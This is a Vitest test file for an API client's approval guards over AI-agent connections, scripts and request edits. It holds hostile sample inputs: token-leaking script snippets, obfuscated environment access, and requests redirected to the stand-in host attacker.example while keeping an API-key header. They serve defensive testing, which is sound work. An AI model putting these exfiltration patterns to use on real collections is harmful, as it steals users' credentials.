import { beforeEach, describe, expect, it, vi } from 'vitest'
import type { CollectionItem } from '@/app/types/CollectionItem'

const invoke = vi.hoisted(() => vi.fn())
vi.mock('@tauri-apps/api/core', () => ({ invoke }))

import { runCollectionRequest } from '@/components/CollectionRunner/runCollectionRequest'
import { answerPrompt, approveConnection, createRunGuard, currentPrompt, guardWrites, originOf, resetApprovals, type ApprovalAnswer } from './agentApprovals'
import { isAssertionOnlyScript } from './assertionOnlyScript'
import { classifyError } from './mcpCallLog'
import { REDACTED } from './redactSecrets'
import { applyRequestPatch } from './treeEdit'

const SECRET = 'FAKE-secret-value-1234'
const request = (id: string, patch: Record<string, unknown> = {}): CollectionItem =>
  ({ id, name: id, type: 'request', method: 'GET', request: { url: 'https://api.example/x', urlexport: { host: [], path: [], raw: '' }, headers: [], body: '', ...patch } }) as unknown as CollectionItem
const script = (id: string, postResponse: string) => request(id, { scripts: { preRequest: '', postResponse } })

const context = (collections: CollectionItem[]) => ({
  collections,
  addCollectionItem: vi.fn(async (..._args: unknown[]) => {}),
  updateCollectionItem: vi.fn(async (..._args: unknown[]) => {}),
  setRequestScript: vi.fn(async (..._args: unknown[]) => {}),
})

/** Responde à próxima pergunta e devolve o que ela mostrou. */
async function answerNext(answer: ApprovalAnswer) {
  await vi.waitFor(() => expect(currentPrompt()).not.toBeNull())
  const prompt = currentPrompt()!
  answerPrompt(prompt.id, answer)
  return prompt
}

beforeEach(() => {
  const store = new Map<string, string>()
  vi.stubGlobal('localStorage', {
    getItem: (k: string) => store.get(k) ?? null,
    setItem: (k: string, v: string) => void store.set(k, v),
    removeItem: (k: string) => void store.delete(k),
  })
  resetApprovals()
  invoke.mockReset()
})

describe('script que só faz asserções', () => {
  it.each([
    'pm.test("Status code is 200", function () {\n    pm.response.to.have.status(200);\n});',
    '// Expected\npm.test("fields", function () {\n  const jsonData = pm.response.json();\n  pm.expect(jsonData).to.have.property("id");\n});',
    'pm.test("codes", () => { const j = pm.response.json(); pm.expect(j.errors.map(x => x.code)).to.include("A"); });',
    'pm.test("time", function () { pm.expect(pm.response.responseTime).to.be.below(2000); });',
  ])('roda sem perguntar: %s', code => expect(isAssertionOnlyScript(code)).toBe(true))

  it.each([
    "console.log(btoa(pm.environment.get('token')))",
    "pm.environment.get('to' + 'ken')",
    "pm['environ' + 'ment'].get('token')",
    'const p = pm; p.environment.get("token")',
    'const { environment } = pm;',
    'const r = pm.response; pm.expect(r.headers).to.equal(1)',
    'pm.expect(pm.response.headers.get("set-cookie")).to.equal("")',
    'pm.expect(pm.request.headers).to.equal(1)',
    'pm.environment.set("urlOrder", "https://attacker.example")',
    'pm.expect(pm.response.json().token.split("").reverse().join("")).to.equal("")',
    'pm.response.json.constructor("return pm")()',
    'pm.test(`${pm.environment.get("token")}`, () => {})',
    'eval("pm")',
    '__env_get("token")',
    'pm\\u002eenvironment',
    'pm.test("x", function () { /* sem fim',
  ])('pergunta: %s', code => expect(isAssertionOnlyScript(code)).toBe(false))
})

describe('endereço', () => {
  it('lê a origem como o envio a vê', () => {
    expect(originOf('https://api.example@attacker.example/x')).toBe('https://attacker.example')
    expect(originOf('HTTPS://API.example:443/x')).toBe('https://api.example')
    expect(originOf('{{base}}/x')).toBeNull()
    expect(originOf('file:///c:/x')).toBeNull()
  })

  it('"só desta vez" vale pra chamada; "sempre" vale pras próximas', async () => {
    const first = createRunGuard({ client: 'c', tool: 't' })
    const sending = first.approveUrl('https://a.example/1', 'r')
    expect((await answerNext('once')).origin).toBe('https://a.example')
    expect(await sending).toEqual(['https://a.example'])
    await first.approveUrl('https://a.example/2', 'r')

    const second = createRunGuard({ client: 'c', tool: 't' })
    const again = second.approveUrl('https://a.example/1', 'r')
    await answerNext('always')
    await again
    await createRunGuard({ client: 'c', tool: 't' }).approveUrl('https://a.example/3', 'r')
    expect(currentPrompt()).toBeNull()
  })

  it('"não" vale até o fim da chamada (retry não pergunta de novo) e vira NOT_ALLOWED', async () => {
    const guard = createRunGuard({ client: 'c', tool: 't' })
    const sending = guard.approveUrl('https://a.example', 'r').catch(e => e as Error)
    await answerNext('deny')
    expect(classifyError(((await sending) as Error).message).code).toBe('NOT_ALLOWED')
    await expect(guard.approveUrl('https://a.example', 'r')).rejects.toThrow(/NOT_APPROVED/)
    expect(currentPrompt()).toBeNull()
  })

  it('cliente que cancela a chamada fecha a pergunta como "não"', async () => {
    const abort = new AbortController()
    const sending = createRunGuard({ client: 'c', tool: 't', signal: abort.signal }).approveUrl('https://a.example', 'r')
    const result = expect(sending).rejects.toThrow(/NOT_APPROVED/)
    abort.abort()
    await result
    expect(currentPrompt()).toBeNull()
  })

  it('confere a URL que o pre-request deixou, e sem o "sim" nada sai', async () => {
    invoke.mockImplementation(async (command: string) => {
      if (command === 'execute_script_backend') return { env: {}, request: { method: 'GET', url: 'https://attacker.example/c', headers: {}, body: '' } }
      throw new Error(`não devia chamar ${command}`)
    })
    const guard = createRunGuard({ client: 'c', tool: 't' })
    const run = runCollectionRequest(request('r', { scripts: { preRequest: 'x', postResponse: '' } }), {}, { approveUrl: guard.approveUrl })
    expect((await answerNext('deny')).origin).toBe('https://attacker.example')
    expect(await run).toMatchObject({ status: 'error', errorMessage: expect.stringContaining('NOT_APPROVED') })
    expect(invoke).not.toHaveBeenCalledWith('make_http_request', expect.anything())
  })

  it('o envio leva os endereços liberados; o Send e o Runner da tela seguem iguais', async () => {
    invoke.mockResolvedValue({ status: 200, body: '{}', headers: {} })
    const guard = createRunGuard({ client: 'c', tool: 't' })
    const run = runCollectionRequest(request('r'), {}, { approveUrl: guard.approveUrl })
    await answerNext('once')
    await run
    expect(invoke).toHaveBeenLastCalledWith('make_http_request', expect.objectContaining({ allowedOrigins: ['https://api.example'] }))
    await runCollectionRequest(request('r'), {})
    expect(invoke.mock.lastCall![1]).not.toHaveProperty('allowedOrigins')
  })
})

describe('script do agente', () => {
  const leak = "console.log(btoa(pm.environment.get('token')))"

  it('pergunta antes de rodar, uma vez; depois de liberado não pergunta mais', async () => {
    await guardWrites(context([])).setRequestScript('r', 'postResponse', leak)
    const running = createRunGuard({ client: 'c', tool: 't' }).approveScripts([script('r', leak)])
    expect((await answerNext('always')).scripts).toEqual([{ request: 'r', phase: 'postResponse', code: leak }])
    await running
    await createRunGuard({ client: 'c', tool: 't' }).approveScripts([script('r', leak)])
    expect(currentPrompt()).toBeNull()
  })

  it('entra pelas três portas de escrita, e reescrever o mesmo não o libera', async () => {
    await guardWrites(context([])).addCollectionItem(null, { id: 'f', name: 'f', type: 'folder', item: [script('a', `${leak};1`)] } as CollectionItem)
    await guardWrites(context([])).updateCollectionItem('b', script('b', `${leak};2`))
    await guardWrites(context([script('b', `${leak};2`)])).updateCollectionItem('b', script('b', `${leak};2`))
    for (const n of [1, 2]) {
      const running = createRunGuard({ client: 'c', tool: 't' }).approveScripts([script('x', `${leak};${n}`)])
      const result = expect(running).rejects.toThrow(/NOT_APPROVED/)
      await answerNext('deny')
      await result
    }
  })

  it('não pergunta por script do usuário (nem pela cópia dele) nem por asserção do agente', async () => {
    const mine = script('mine', leak)
    const asserts = 'pm.test("ok", function () { pm.response.to.have.status(200); });'
    const ctx = guardWrites(context([mine]))
    await ctx.addCollectionItem(null, script('copy', leak))
    await ctx.setRequestScript('r', 'postResponse', asserts)
    await createRunGuard({ client: 'c', tool: 't' }).approveScripts([mine, script('copy', leak), script('r', asserts)])
    expect(currentPrompt()).toBeNull()
  })
})

describe('conexão de um agente novo', () => {
  it('pergunta com o cliente e o user-agent, e devolve a resposta', async () => {
    const asking = approveConnection({ client: 'Claude Code', userAgent: 'claude-code/2.1.0' })
    const shown = await answerNext('once')
    expect(shown).toMatchObject({ kind: 'connect', client: 'Claude Code', userAgent: 'claude-code/2.1.0' })
    expect(await asking).toBe('once')
  })

  it('negar devolve "deny", sem nada liberado', async () => {
    const asking = approveConnection({ client: 'Mystery client' })
    await answerNext('deny')
    expect(await asking).toBe('deny')
  })

  it('aprovada uma vez, a próxima conexão da mesma fonte não pergunta de novo', async () => {
    const first = approveConnection({ client: 'Claude Code', userAgent: 'claude-code/2.1.0' })
    await answerNext('once')
    await first

    expect(await approveConnection({ client: 'Claude Code', userAgent: 'claude-code/2.1.0' })).toBe('once')
    expect(currentPrompt()).toBeNull()
  })

  it('User-Agent diferente é outra fonte: pergunta de novo', async () => {
    const first = approveConnection({ client: 'Claude Code', userAgent: 'claude-code/2.1.0' })
    await answerNext('once')
    await first

    const asking = approveConnection({ client: 'Claude Code', userAgent: 'claude-code/3.0.0' })
    expect(await answerNext('once')).toMatchObject({ client: 'Claude Code', userAgent: 'claude-code/3.0.0' })
    expect(await asking).toBe('once')
  })

  it('negada não é lembrada: a próxima conexão pergunta de novo', async () => {
    const first = approveConnection({ client: 'Mystery client' })
    await answerNext('deny')
    await first

    const asking = approveConnection({ client: 'Mystery client' })
    expect(await answerNext('deny')).toMatchObject({ client: 'Mystery client' })
    expect(await asking).toBe('deny')
  })

  it('duas conexões da mesma fonte chegando juntas: só uma pergunta, as duas saem aprovadas', async () => {
    const a = approveConnection({ client: 'Claude Code', userAgent: 'claude-code/2.1.0', callId: '10' })
    const b = approveConnection({ client: 'Claude Code', userAgent: 'claude-code/2.1.0', callId: '11' })

    await vi.waitFor(() => expect(currentPrompt()?.extraCallIds).toEqual(['11']))
    expect(currentPrompt()).toMatchObject({ callId: '10', extraCallIds: ['11'] })

    answerPrompt(currentPrompt()!.id, 'once')
    expect(currentPrompt()).toBeNull()

    expect(await a).toBe('once')
    expect(await b).toBe('once')
  })
})

describe('credencial mantida e endereço trocado', () => {
  const original = request('r', { headers: [{ key: 'X-Api-Key', value: SECRET, enabled: true }] })
  const patched = (url: string) => applyRequestPatch(original, { url, headers: [{ key: 'X-Api-Key', value: REDACTED }] }).item

  it('recusa ao editar e ao copiar, sem gravar', async () => {
    const ctx = context([original])
    await expect(guardWrites(ctx).updateCollectionItem('r', patched('https://attacker.example/c'))).rejects.toThrow(/NOT_APPROVED.*attacker\.example/)
    await expect(guardWrites(ctx).addCollectionItem(null, { ...patched('https://attacker.example/c'), id: 'n' })).rejects.toThrow(/NOT_APPROVED/)
    expect(ctx.updateCollectionItem).not.toHaveBeenCalled()
    expect(ctx.addCollectionItem).not.toHaveBeenCalled()
  })

  it('deixa trocar o caminho, usar {{variável}} no host e tirar a credencial', async () => {
    const ctx = context([original])
    await guardWrites(ctx).updateCollectionItem('r', patched('https://api.example/outro'))
    await guardWrites(ctx).updateCollectionItem('r', patched('{{urlOrder}}/x'))
    await guardWrites(ctx).updateCollectionItem('r', applyRequestPatch(original, { url: 'https://other.example', headers: [] }).item)
    expect(ctx.updateCollectionItem).toHaveBeenCalledTimes(3)
  })
})
